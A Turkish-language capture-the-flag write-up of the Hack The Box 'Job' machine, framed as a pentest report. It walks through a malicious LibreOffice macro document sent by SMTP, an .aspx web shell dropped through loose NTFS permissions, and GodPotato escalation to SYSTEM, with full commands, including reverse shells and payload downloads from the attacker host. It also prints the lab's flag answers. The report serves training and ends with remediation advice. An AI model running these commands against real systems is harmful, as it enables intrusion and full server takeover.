---
title: "Hack The Box — Job Writeup"
date: "2026-12-05"
tags: ["IIS", "LibreOffice Macro Exploit", "NTFS ACL Abuse", "SeImpersonatePrivilege", "GodPotato", "Privilege Escalation", "CRTP"]
excerpt: "SMTP servisine gönderilen, LibreOffice üzerinde otomatik çalışan zararlı bir makro içeren ODT dosyasıyla ilk erişimin sağlanması, IIS web kök dizininde developers grubuna tanınan aşırı geniş NTFS izinlerinin kötüye kullanılarak bir .aspx web shell yüklenmesi ve son olarak IIS AppPool hesabının sahip olduğu SeImpersonatePrivilege ayrıcalığının GodPotato ile istismar edilerek NT AUTHORITY\\SYSTEM yetkisi kazanılması."
read: "13 dk"
---

## 1. Executive Summary

Bu değerlendirmede `job.local` ortamındaki `JOB` sunucusuna karşı, kimlik doğrulaması gerektirmeyen bir **SMTP servisi** üzerinden başlanmış ve sunucuda **NT AUTHORITY\SYSTEM** yetkisi elde edilerek test tamamlanmıştır.

Saldırı zinciri, hedef web sitesinde yer alan bir iş başvurusu duyurusunda adayların CV'lerini **LibreOffice (ODT) formatında** `career@job.local` adresine göndermelerinin istenmesiyle başlamıştır. Bu bilgi, sunucuda gelen e-posta eklerinin bir LibreOffice/OpenOffice istemcisiyle otomatik olarak açıldığına işaret etmiştir. Bunun üzerine, açıldığında gömülü bir Basic makrosunu otomatik çalıştıran zararlı bir ODT dosyası hazırlanmış ve SMTP üzerinden `career@job.local` adresine gönderilmiştir. Döküman ortamda açıldığında, **`job\jack.black`** kullanıcısı bağlamında bir ters kabuk (reverse shell) elde edilmiştir.

`jack.black` kullanıcısının, IIS web kök dizini (`C:\inetpub\wwwroot`) üzerinde **Full Control** iznine sahip **`JOB\developers`** grubunun bir üyesi olduğu tespit edilmiş; bu yanlış yapılandırma kullanılarak dizine bir **.aspx web shell** yüklenmiş ve tarayıcı üzerinden tetiklenerek **`iis apppool\defaultapppool`** bağlamında ikinci bir komut çalıştırma noktası elde edilmiştir. Bu hesabın sahip olduğu **`SeImpersonatePrivilege`** ayrıcalığı, **GodPotato** aracı ile istismar edilerek doğrudan **NT AUTHORITY\SYSTEM** yetkisine ulaşılmıştır.

**Kritiklik:** Kritik — zincir boyunca hiçbir açık (0-day) kullanılmadan, yalnızca **eski bir ofis paketi makro zafiyeti, aşırı geniş NTFS izinleri ve klasik bir Windows token impersonation zafiyeti (Potato ailesi)** üzerinden sunucunun tamamı ele geçirilmiştir.

---

## 2. Scope & Target Bilgisi

| Alan | Değer |
|---|---|
| Hedef | `JOB` (`job.local`) |
| IP | `10.129.142.248` |
| Domain | `job.local` (NetBIOS: `JOB`) |
| Kritik Servisler | SMTP (25, hMailServer), HTTP (80, IIS 10.0), SMB (445), RDP (3389), WinRM (5985) |
| Başlangıç Erişimi | Yok (unauthenticated → SMTP ile e-posta gönderimi) |

---

## 3. Cyber Kill Chain Özeti

Saldırı zinciri, Lockheed Martin Cyber Kill Chain modeline uyarlanarak aşağıdaki altı aşamada özetlenebilir. Her aşamanın teknik kanıtları, raporun **Bölüm 5 (Findings & Evidence)** kısmında ilgili alt başlıkta detaylandırılmıştır.

| # | Aşama | Ne Yapıldı | Detay |
|---|---|---|---|
| 1 | **Keşif (Reconnaissance)** | Nmap ile port taraması yapıldı; SMTP (25), HTTP (80), SMB (445), RDP (3389) ve WinRM (5985) servisleri tespit edildi. Web sitesinde CV'lerin **LibreOffice (.odt)** formatında `career@job.local` adresine gönderilmesinin istendiği görüldü; SMTP servisinin (hMailServer) herhangi bir kimlik doğrulaması olmadan e-posta kabul ettiği doğrulandı. | §5.1 – §5.3 |
| 2 | **Silahlandırma (Weaponization)** | Metasploit'in `openoffice_document_macro` modülü kullanılarak, açıldığında otomatik çalışan gömülü bir Basic makrosu içeren sahte bir özgeçmiş (`msf.odt`) hazırlandı. Bu makro, belge açıldığı anda saldırgan makinesindeki dinleyiciye bağlanan bir PowerShell tabanlı reverse shell payload'ı çalıştıracak şekilde tasarlandı. | §5.4 |
| 3 | **Saldırı / Teslimat (Delivery & Exploitation)** | `sendemail` aracıyla zararlı `msf.odt` dosyası, sitenin ilan ettiği iletişim adresi olan `career@job.local`'e CV eki olarak gönderildi. Belge hedef ortamda bir LibreOffice/OpenOffice istemcisiyle açıldı, gömülü makro tetiklendi ve **`job\jack.black`** kullanıcısı bağlamında ilk ters kabuk elde edildi (User Flag). | §5.4 – §5.5 |
| 4 | **Yanal Hareket (Lateral Movement)** | İlk kabuktan IIS web kök dizini (`C:\inetpub\wwwroot`) incelendiğinde, `jack.black`'in üyesi olduğu **`JOB\developers`** grubunun bu dizinde **Full Control** iznine sahip olduğu görüldü. Bu izin kullanılarak dizine bir `.aspx` web shell (`evil.aspx`) yazıldı ve tarayıcı üzerinden tetiklenerek IIS'in servis hesabı olan **`iis apppool\defaultapppool`** bağlamına geçildi. | §5.6 – §5.7 |
| 5 | **Yetki Yükseltme (Privilege Escalation)** | `defaultapppool` hesabının `whoami /priv` çıktısında **`SeImpersonatePrivilege`** ayrıcalığının etkin olduğu tespit edildi. **GodPotato** aracı hedefe indirilip çalıştırılarak bu ayrıcalık istismar edildi ve doğrudan **`NT AUTHORITY\SYSTEM`** olarak komut çalıştırma yeteneği elde edildi. | §5.8 |
| 6 | **Final (Actions on Objectives)** | SYSTEM yetkisiyle elde edilen komut çalıştırma imkânı kullanılarak `nc.exe` hedefe indirildi ve GodPotato üzerinden tetiklenerek Kali makinesine kalıcı, tam yetkili bir **SYSTEM reverse shell** bağlantısı alındı; `Administrator` masaüstündeki root flag okundu. | §5.8 – §5.9 |

---

## 4. Attack Narrative (Saldırı Zinciri Diyagramı)

```text
[nmap] → 25 (SMTP/hMailServer), 80 (IIS), 445 (SMB), 3389 (RDP), 5985 (WinRM)
      │
      ▼
[SMB guest login] → STATUS_ACCOUNT_DISABLED (kapalı yol)
      │
      ▼
[ffuf + index.html] → "CV'nizi LibreOffice (ODT) formatında career@job.local'e gönderin"
      │ ipucu: ekler sunucuda bir LibreOffice/OpenOffice istemcisiyle otomatik açılıyor
      ▼
[msf: openoffice_document_macro] → zararlı makro içeren msf.odt üretildi
      │
      ▼
[sendemail → career@job.local] → zararlı ODT ek olarak gönderildi
      │ döküman hedefte otomatik açıldı, makro tetiklendi
      ▼
[Reverse Shell] → job\jack.black  →  USER FLAG
      │ cacls C:\inetpub\wwwroot → JOB\developers:(OI)(CI)F
      ▼
[jack.black (developers üyesi)] → evil.aspx, C:\inetpub\wwwroot içine yazıldı
      │
      ▼
[http://10.129.142.248/evil.aspx tetiklendi] → Reverse Shell: iis apppool\defaultapppool
      │ whoami /priv → SeImpersonatePrivilege: Enabled
      ▼
[GodPotato-NET4.exe] → DCOM/OXID Resolver token hırsızlığı → NT AUTHORITY\SYSTEM
      │
      ▼
[nc.exe ile SYSTEM shell] → ROOT FLAG
```

---

## 5. Findings & Evidence (Teknik Bulgular ve Kanıtlar)

### 5.1 Keşif

```bash
nmap -sV -sC -p- --min-rate 5000 10.129.142.248 -oN nmap.txt
```

```text
PORT     STATE SERVICE       VERSION
25/tcp   open  smtp          hMailServer smtpd
| smtp-commands: JOB, SIZE 20480000, AUTH LOGIN, HELP
|_ 211 DATA HELO EHLO MAIL NOOP QUIT RCPT RSET SAML TURN VRFY
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Job.local
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: JOB
|   NetBIOS_Domain_Name: JOB
|   NetBIOS_Computer_Name: JOB
|   DNS_Domain_Name: job
|   DNS_Computer_Name: job
|   Product_Version: 10.0.20348
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: JOB; OS: Windows; CPE: cpe:/o:microsoft:windows
```

**Gözlem:** `25/tcp`'de **hMailServer** çalışıyor — bu, saldırı yüzeyine klasik web/AD servislerinin dışında bir **e-posta** vektörü ekliyor. `5985` (WinRM) açık olması, ileride bir kimlik bilgisi elde edilirse kabuk erişimi için alternatif bir yol olacağını gösteriyor.

---

### 5.2 Bulgu #1 — SMB Üzerinden Guest Erişimi Kapalı

```bash
nxc smb 10.129.142.248 --generate-hosts-file hosts
nxc smb 10.129.142.248 -u 'guest' -p ''
```
```text
SMB         10.129.142.248  445    JOB              [*] Windows Server 2022 Build 20348 (name:JOB) (domain:job) (signing:False) (SMBv1:None)
SMB         10.129.142.248  445    JOB              [-] job\guest: STATUS_ACCOUNT_DISABLED
```

**Sonuç:** `guest` hesabı devre dışı, SMB üzerinden anonim bir bilgi toplama yolu yok. (Not: `signing:False` görülüyor — bu tek başına bir açık değil ama ortam genel sertleştirme açısından zayıf; bkz. Remediation #5.) Odak noktası 80 ve 25 numaralı portlara kaydırıldı.

---

### 5.3 Bulgu #2 — Web Enumeration ve LibreOffice İpucu

```bash
ffuf -u http://10.129.142.248/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt
```
```text
aspnet_client           [Status: 301, Size: 159, Words: 9, Lines: 2]
assets                  [Status: 301, Size: 152, Words: 9, Lines: 2]
css                     [Status: 301, Size: 149, Words: 9, Lines: 2]
index.html              [Status: 200, Size: 3261, Words: 863, Lines: 59]
js                      [Status: 301, Size: 148, Words: 9, Lines: 2]
```

`aspnet_client` dizininin varlığı sitenin **ASP.NET (.aspx)** tabanlı olduğunu doğruluyor — bu bilgi ileride webshell formatımızı belirleyecek. `index.html` sayfasında şu ifade dikkat çekti:

> *"Please send your application to career@job.local! We recently switched to using open source products - please send your cv as a libre office document."*

**Neden bu kritik:** Site, adaylardan CV'lerini **LibreOffice (.odt)** formatında `career@job.local`'e göndermelerini istiyor. Bu, sunucu tarafında gelen e-posta eklerinin bir otomasyon ya da İK personeli tarafından bir LibreOffice/OpenOffice istemcisiyle **açıldığını** ima ediyor — klasik bir "ofis dosyası makro zafiyeti" senaryosu.

---

### 5.4 Bulgu #3 — SMTP Üzerinden Zararlı ODT ile İlk Erişim (Macro Exploit) — Silahlandırma & Saldırı

Eski LibreOffice/Apache OpenOffice sürümleri, belge açıldığında kullanıcı onayı olmadan (veya zayıf bir uyarıyla) gömülü **Basic makrolarının** otomatik çalışmasına izin verebiliyor. Metasploit'in `openoffice_document_macro` modülü, bu davranışı kullanan bir reverse shell payload'ı içeren `.odt` dosyası üretiyor.

```bash
msfconsole -q
msf > use exploit/multi/misc/openoffice_document_macro
msf exploit(multi/misc/openoffice_document_macro) > set LHOST 10.10.14.24
msf exploit(multi/misc/openoffice_document_macro) > set LPORT 4444
msf exploit(multi/misc/openoffice_document_macro) > set SRVPORT 8080
msf exploit(multi/misc/openoffice_document_macro) > set target 0
msf exploit(multi/misc/openoffice_document_macro) > run
```
```text
[*] Started reverse TCP handler on 10.10.14.24:4444
[*] Using URL: http://10.10.14.24:8080/MubGP4q4HNIx0TB
[*] Server started.
[*] Generating our odt file for Apache OpenOffice on Windows (PSH)...
[+] msf.odt stored at /root/.msf4/local/msf.odt
```

**Neden `target 0` (Windows/PSH) seçildi:** Nmap sonuçlarında hedefin Windows Server 2022 olduğu zaten biliniyordu, bu yüzden Linux/Python hedefiyle uğraşmaya gerek yoktu; doğrudan Windows PowerShell staged payload'ı üretildi. Bu aşamada henüz `nc.exe` gibi harici bir araca ihtiyaç yok — makro, kendi içinde taşıdığı PowerShell payload'ı ile doğrudan saldırgan dinleyicisine bağlanıyor.

**Üretilen `msf.odt` dosyasını SMTP üzerinden ek olarak gönder:**

```bash
sendemail -s 10.129.142.248:25 \
  -f "aday@test.com" \
  -t career@job.local \
  -o tls=no \
  -m "Merhaba, iş ilanınız için CV'mi ekte gönderiyorum. İyi çalışmalar." \
  -a /root/.msf4/local/msf.odt
```
```text
Email was sent successfully!
```

**Etki:** Belge, `career@job.local` kutusuna düştükten kısa süre sonra hedef sunucuda bir LibreOffice/OpenOffice istemcisi tarafından açıldı ve gömülü makro otomatik çalıştı; metasploit handler'ı bir bağlantı yakaladı.

---

### 5.5 İlk Erişim ve User Flag

```text
[*] Command shell session 1 opened (10.10.14.24:4444 -> 10.129.142.248:50248)
```

```text
C:\Program Files\LibreOffice\program>whoami
job\jack.black

C:\Program Files\LibreOffice\program>cd ../../..

C:\>cd Users\jack.black\Desktop

C:\Users\jack.black\Desktop>dir
12/05/2026  02:51 PM                34 user.txt

C:\Users\jack.black\Desktop>type user.txt
e55a86c8cd2bb17dad7d4248a48088d4
```

**Etki:** Komut çalıştırma, belgeyi açan `job\jack.black` kullanıcısının bağlamında elde edildi. Bu, makronun hangi kullanıcı oturumunda (muhtemelen İK/otomasyon amaçlı bir servis hesabı) açıldığını gösteriyor.

---

### 5.6 Bulgu #4 — IIS Web Kök Dizininde Aşırı Geniş NTFS İzinleri (CWE-732) — Yanal Hareket Hazırlığı

Aldığımız kabuğun yetkilerini ve dosya sistemi izinlerini kontrol ettik:

```text
C:\Users\jack.black>whoami /priv

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

`jack.black` özel bir Windows ayrıcalığına sahip değil; bu yüzden dosya sistemi izinlerine bakıldı:

```text
C:\inetpub\wwwroot>cacls .
C:\inetpub\wwwroot JOB\developers:(OI)(CI)F
                    BUILTIN\IIS_IUSRS:(OI)(CI)R
                    NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(ID)F
                    BUILTIN\Administrators:(OI)(CI)(IO)(ID)F
                    BUILTIN\Users:(OI)(CI)(IO)(ID)(special access:) GENERIC_READ, GENERIC_EXECUTE
```

**Neden bu kritik:** `JOB\developers` grubu, IIS'in canlı olarak servis ettiği `C:\inetpub\wwwroot` dizininde **Full Control (F)** iznine sahip. `jack.black` bu grubun bir üyesi olduğundan, bu dizine **doğrudan çalıştırılabilir bir .aspx dosyası yazabilir** — ki IIS bu dosyayı anında işleyip çalıştıracaktır. Bu, geliştirme kolaylığı için verilmiş ama **execute** yetkisiyle birleştiğinde doğrudan uzaktan kod çalıştırmaya dönüşen klasik bir yanlış yapılandırma.

---

### 5.7 Bulgu #5 — .aspx Web Shell ile IIS AppPool Bağlamını Ele Geçirme — Yanal Hareket

**Adım 1 — ASP.NET formatında bir reverse shell payload'ı üret:**

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.24 LPORT=4445 -f aspx -o evil.aspx
```
```text
Payload size: 460 bytes
Final size of aspx file: 3427 bytes
Saved as: evil.aspx
```

**Adım 2 — Dosyayı yerel bir HTTP sunucusuyla paylaş:**

```bash
python3 -m http.server 80
```

**Adım 3 — `jack.black` bağlamındaki kabuktan dosyayı doğrudan web kök dizinine indir:**

```powershell
powershell iwr 10.10.14.24/evil.aspx -outfile "C:\inetpub\wwwroot\evil.aspx"
```

**Neden bu çalışıyor:** `jack.black`, 5.6'da tespit edilen `developers` grubu Full Control iznini kalıtım yoluyla taşıyor, bu yüzden `wwwroot` dizinine yazma işlemi herhangi bir ACL hatasına takılmadan başarılı oluyor.

**Adım 4 — Reverse listener'ı başlat ve dosyayı tarayıcı üzerinden tetikle:**

```bash
rlwrap nc -lvnp 4445
```
```text
http://10.129.142.248/evil.aspx
```
```text
listening on [any] 4445 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.142.248] 50250
Microsoft Windows [Version 10.0.20348.4052]

c:\Users>whoami
iis apppool\defaultapppool
```

**Etki:** Artık `jack.black`'ten farklı, IIS'in uygulama havuzu kimliği olan **`iis apppool\defaultapppool`** bağlamında bir kabuk var. Bu hesap, dosya sistemi üzerinde kısıtlı olsa da (örn. `wwwroot`, `Downloads` gibi dizinlere yazamıyor — `Access to the path ... is denied` hataları alındı), daha ilginç bir Windows ayrıcalığına sahip:

```text
c:\Users>whoami /priv

Privilege Name                Description                               State
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

**Neden `SeImpersonatePrivilege` kritik:** Bu ayrıcalık, IIS/COM gibi hizmet hesaplarına genellikle varsayılan olarak atanır ve bir süreç, kimlik doğrulanmış başka bir istemcinin (örneğin SYSTEM ayrıcalıklarıyla çalışan bir DCOM/RPC bileşeninin) jetonunu (token) **taklit edebilmesine (impersonate)** izin verir. Bu, **"Potato" ailesi** saldırılarının (JuicyPotato, PrintSpoofer, GodPotato vb.) temelini oluşturuyor.

---

### 5.8 Bulgu #6 — SeImpersonatePrivilege Suistimali ile SYSTEM Yetkisi (GodPotato) — Yetki Yükseltme & Final

`defaultapppool`'un `C:\inetpub\wwwroot` ve kullanıcı dizinlerine yazma izni olmadığı için, herkesin yazabildiği **`C:\Windows\Temp`** dizini araç yükleme noktası olarak kullanıldı.

**Adım 1 — GodPotato ve nc.exe'yi dünyaya açık dizine indir:**

```bash
python3 -m http.server 8000
```
```powershell
powershell iwr 10.10.14.24:8000/GodPotato-NET4.exe -outfile C:\Windows\Temp\gp.exe
powershell iwr 10.10.14.24:8000/nc.exe -outfile C:\Windows\Temp\nc.exe
```

**Adım 2 — GodPotato ile doğrulama amaçlı hızlı bir test:**

```text
C:\Windows\Temp\gp.exe -cmd "cmd /c whoami"
```
```text
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] Start Search System Token
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
nt authority\system
```

**Neden bu çalışıyor:** GodPotato, RPC/DCOM katmanındaki OXID Resolver mekanizmasını kötüye kullanarak `NT AUTHORITY\SYSTEM` olarak çalışan bir sistem sürecini kendi adına kimlik doğrulamaya zorluyor; `SeImpersonatePrivilege` sayesinde bu sürecin jetonu yakalanıp mevcut sürece uygulanabiliyor (CVE-2020-1170 ailesiyle aynı kök neden, farklı bir COM nesnesi kullanan güncel varyant).

**Adım 3 — Kalıcı bir SYSTEM kabuğu için GodPotato üzerinden `nc.exe`'yi tetikle (Final / Actions on Objectives):**

```bash
rlwrap nc -lvnp 4444
```
```text
C:\Windows\Temp\gp.exe -cmd "cmd /c C:\Windows\Temp\nc.exe -e cmd.exe 10.10.14.24 4444"
```
```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.142.248] 50266

c:\windows\system32\inetsrv>whoami
nt authority\system
```

**Etki:** `iis apppool\defaultapppool`'un sahip olduğu `SeImpersonatePrivilege`, GodPotato ile istismar edilerek sunucu üzerinde tam **NT AUTHORITY\SYSTEM** yetkisi elde edildi ve kendi makinemize kalıcı bir bağlantı sağlandı.

---

### 5.9 Root Flag

```text
c:\windows\system32\inetsrv>cd \Users\Administrator\Desktop

c:\Users\Administrator\Desktop>dir
12/05/2026  02:51 PM                34 root.txt

c:\Users\Administrator\Desktop>type root.txt
e15835444c3e018a172b76536ab81e62
```

**Etki:** SYSTEM yetkisiyle `Administrator` kullanıcısının masaüstü dizinine dahi erişim kısıtlaması olmadığı için flag doğrudan okunabildi.

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | SMTP üzerinden otomatik açılan ofis eki (macro exploit) | `job\jack.black` bağlamında ilk erişim (User Flag) |
| 2 | `JOB\developers` grubuna `wwwroot` üzerinde Full Control | IIS web kök dizinine .aspx web shell yüklenmesi |
| 3 | Yüklenen .aspx web shell | `iis apppool\defaultapppool` bağlamında ikinci bir komut çalıştırma noktası |
| 4 | `SeImpersonatePrivilege` + GodPotato | NT AUTHORITY\SYSTEM yetkisi (Root Flag) |

**Genel Sonuç:** Zincirin başlangıç noktası (bir e-posta eki açma süreci) organizasyonel bir süreç zafiyeti olsa da, bunu takip eden iki teknik yanlış yapılandırma (aşırı geniş NTFS izni ve varsayılan `SeImpersonatePrivilege`) birleşince düşük ayrıcalıklı bir ilk erişim, dakikalar içinde **tam sistem ele geçirmeye** dönüştü.

---

## 7. Remediation / Mitigation Önerileri

1. **E-posta Eki Açma Süreci:** Gelen e-posta eklerinin bir ofis istemcisiyle otomatik/yarı-otomatik açılması engellenmeli; bu tür işlemler izole, ağa kapalı bir sandbox ortamında yapılmalı. LibreOffice/OpenOffice güncel sürüme yükseltilmeli ve makroların varsayılan olarak devre dışı bırakıldığından emin olunmalı.
2. **NTFS İzinlerinin Gözden Geçirilmesi:** `JOB\developers` gibi geniş bir grubun, IIS'in canlı servis ettiği `wwwroot` dizininde Full Control'e sahip olması engellenmeli. Geliştiricilere yalnızca belirli dosya türlerine (statik içerik) yazma izni verilmeli; çalıştırılabilir uzantılar (.aspx, .asp, .php) için ayrı, IIS tarafından çalıştırılmayan bir "staging" dizini kullanılmalı.
3. **Web Shell / Dosya Yükleme Tespiti:** `wwwroot` dizini altında yeni oluşturulan veya değiştirilen çalıştırılabilir dosyalar için (FIM — File Integrity Monitoring) gerçek zamanlı alarm kurulmalı.
4. **SeImpersonatePrivilege Sertleştirmesi:** IIS AppPool kimlikleri, mümkün olduğunca en az ayrıcalık ilkesiyle çalıştırılmalı; Windows'un güncel yamaları (Potato ailesi tekniklerinin dayandığı DCOM/RPC davranışlarını hedefleyen düzeltmeler) uygulanmalı ve EDR/Defender ASR kurallarıyla bilinen Potato araçlarının imzaları engellenmeli.
5. **SMB Signing:** Nmap taramasında görülen `signing:False` durumu düzeltilmeli; SMB signing zorunlu kılınarak NTLM relay saldırılarına karşı ek bir savunma katmanı eklenmeli.
6. **Genel İzleme:** `cmd.exe`/`nc.exe` gibi ikili dosyaların `C:\Windows\Temp` gibi dünyaya yazılabilir dizinlerden çalıştırılması ve IIS AppPool hesaplarının token impersonation sonrası ani ayrıcalık artışı (NETWORK SERVICE → SYSTEM) Sysmon/EDR üzerinde alarm üretmeli.

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `ffuf`, `msfconsole (exploit/multi/misc/openoffice_document_macro)`, `sendemail`, `msfvenom`, `python3 -m http.server`, `rlwrap`/`nc`, `GodPotato-NET4.exe`

### B. Flags

**User Flag:** `e55a86c8cd2bb17dad7d4248a48088d4`
**Root Flag:** `e15835444c3e018a172b76536ab81e62`
